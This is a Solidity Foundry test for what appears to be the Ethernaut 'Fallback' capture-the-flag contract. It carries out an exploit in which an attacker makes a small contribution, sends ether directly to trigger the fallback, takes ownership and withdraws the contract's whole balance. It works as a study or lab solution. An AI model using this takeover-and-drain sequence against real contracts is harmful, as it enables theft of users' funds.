// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;
import {Test, console2} from "../lib/forge-std/src/Test.sol";
import {Fallback} from "../src/Fallback.sol";

contract FallbackTest is Test {
    Fallback fb;
    address owner = makeAddr("owner");
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");
    uint256 constant USER_BALANCE = 1 ether;
 
    function setUp() public {
        vm.prank(owner); 
        fb = new Fallback();

        vm.deal(victim, USER_BALANCE);
        vm.deal(attacker, USER_BALANCE);

    }

    function testAttackerCanClaimOwnerShipAndDrainTheContract() public  {
        vm.prank(victim);
            fb.contribute{value: 0.0009 ether}();

        uint256 attackerBalanceBefore = attacker.balance;

        vm.startPrank(attacker);
        fb.contribute{value: 0.0009 ether}();
         (bool success, ) = address(fb).call{value: 0.0001 ether}("");
        require(success, "Send failed");
        uint256 contractBalanceBefore  = address(fb).balance;
            fb.withdraw();
        vm.stopPrank();

        uint256 attackerBalance = attacker.balance;

         assertEq(fb.owner(), attacker, "attacker should be owner");
         assertEq(address(fb).balance, 0, "Contract balance should be zero");
        assertEq(attackerBalance, attackerBalanceBefore + contractBalanceBefore -0.001 ether, "Attacker should have drained the contract");
        console2.log("Attacker balance after: ", attackerBalance);
    }
}